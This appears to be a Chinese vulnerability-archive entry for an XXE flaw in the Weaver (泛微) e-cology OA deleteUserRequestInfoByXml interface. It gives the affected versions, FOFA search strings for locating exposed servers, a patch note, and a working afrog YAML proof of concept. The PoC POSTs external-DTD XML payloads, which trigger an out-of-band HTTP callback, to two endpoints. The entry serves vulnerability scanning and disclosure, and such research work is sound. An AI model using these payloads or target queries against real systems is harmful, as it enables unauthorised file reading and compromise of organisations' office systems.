---
title: 'ecology-oa-deleteuserrequestinfobyxml-xxe: 泛微 OA deleteUserRequestInfoByXml XXE'
cve: ''
severity: 高危
type: ''
vendor: 泛微
product: 泛微OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-oa-deleteuserrequestinfobyxml-xxe.yaml
biupoc_url: https://poc.biu.life/ti/KORarUVleb-EYK5QtY6HoTJYMediTJ0LWFnlkw4sIQVdQvnslzQu3fxhyDfCmhB_VgoZeayDUZTNt9rlrSXsd3u5pQzT1evwMeSOVLT5r9aCvHH3vcVJygtAJLOOZ8t4Qw
references:
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3deleteRequestInfoByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1899864.html
- https://github.com/Asura88/deleteUserRequestInfoByXml
- http://www.gzwangan.com/?p=3302
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/ecology-deleteUserRequestInfoByXml-xxe.yaml
- https://pentest-tools.com/vulnerabilities-exploits/ecologyoa-deleteuserrequestinfobyxml-xml-external-entity-injection_24437
- https://github.com/Secur1ty0/Xray-pocs/blob/main/ecology-deleteuserrequestinfobyxml-xxe.yml
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
- https://jx-yanxin.com/h-nd-10.html
---

# ecology-oa-deleteuserrequestinfobyxml-xxe: 泛微 OA deleteUserRequestInfoByXml XXE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KORarUVleb-EYK5QtY6HoTJYMediTJ0LWFnlkw4sIQVdQvnslzQu3fxhyDfCmhB_VgoZeayDUZTNt9rlrSXsd3u5pQzT1evwMeSOVLT5r9aCvHH3vcVJygtAJLOOZ8t4Qw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：泛微OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

泛微e-cology某处功能点最初针对用户输入的过滤不太完善，导致在处理用户输入时可触发XXE。后续修复规则依旧可被绕过，本次漏洞即为之前修复规则的绕过。攻击者可利用该漏洞列目录、读取文件，甚至可能获取应用系统的管理员权限。e-cology 9.x 增量补丁版本 < 10.58.1fofa: app="泛微-协同商务系统"fofa: app="泛微-协同办公OA"

## PoC

```yaml
id: ecology-oa-deleteuserrequestinfobyxml-xxe

info:
  name: 泛微 OA deleteUserRequestInfoByXml XXE
  author: xpoc
  severity: high
  verified: true
  description: |-
    泛微e-cology某处功能点最初针对用户输入的过滤不太完善，导致在处理用户输入时可触发XXE。后续修复规则依旧可被绕过，本次漏洞即为之前修复规则的绕过。攻击者可利用该漏洞列目录、读取文件，甚至可能获取应用系统的管理员权限。
    e-cology 9.x 增量补丁版本 < 10.58.1
    fofa: app="泛微-协同商务系统"
    fofa: app="泛微-协同办公OA"
  solutions: 安装增量补丁10.58.1，使用10.58.1全量补丁修复无效。
  reference:
    - https://mp.weixin.qq.com/s/YT64vy3tbAoxj6CQ7XWgUA
    - https://mp.weixin.qq.com/s/nqGZL2Ny6m9wrNqlWqu4-Q
    - https://mp.weixin.qq.com/s/6p7-R5_VOeDUUobMuqYGcA
    - https://stack.chaitin.com/tool/detail?id=1036
  tags: ecology,oa,xxe
  created: 2023/07/12

set:
  oob: oob()
  oobHTTP: oob.HTTP
rules:
  r0:
    request:
      method: POST
      path: /rest/ofs/deleteUserRequestInfoByXml
      headers:
        Content-Type: application/xml
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <!DOCTYPE syscode SYSTEM "{{oobHTTP}}">
        <M><syscode>&send;</syscode></M>
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
  r1:
    request:
      method: POST
      path: /rest/ofs/ReceiveCCRequestByXml
      headers:
        Content-Type: application/xml
      body: |
        <?xml version="1.0" encoding="utf-8"?>
        <!DOCTYPE syscode SYSTEM "{{oobHTTP}}">
        <M><syscode>&send;</syscode></M>
    expression: oobCheck(oob, oob.ProtocolHTTP, 3)
expression: r0() || r1()
```

独立文件：[`pocs/2025/2025_ecology-oa-deleteuserrequestinfobyxml-xxe-泛微-oa-deleteuserrequestinfobyxml-xxe.yaml`](../../pocs/2025/2025_ecology-oa-deleteuserrequestinfobyxml-xxe-泛微-oa-deleteuserrequestinfobyxml-xxe.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ecology-oa-deleteuserrequestinfobyxml-xxe.yaml
- https://www.cnblogs.com/pursue-security/p/17677321.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B3%9B%E5%BE%AEOA/%E6%B3%9B%E5%BE%AEE-Cology%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3deleteRequestInfoByXml%E5%AD%98%E5%9C%A8XXE%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/1899864.html
- https://github.com/Asura88/deleteUserRequestInfoByXml
- http://www.gzwangan.com/?p=3302
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/weaver/ecology/ecology-deleteUserRequestInfoByXml-xxe.yaml
- https://pentest-tools.com/vulnerabilities-exploits/ecologyoa-deleteuserrequestinfobyxml-xml-external-entity-injection_24437
- https://github.com/Secur1ty0/Xray-pocs/blob/main/ecology-deleteuserrequestinfobyxml-xxe.yml
- https://mrxn.net/jswz/e-cology-ReceiveTodoRequestByXml-xmlToMap-XXE.html
- https://jx-yanxin.com/h-nd-10.html
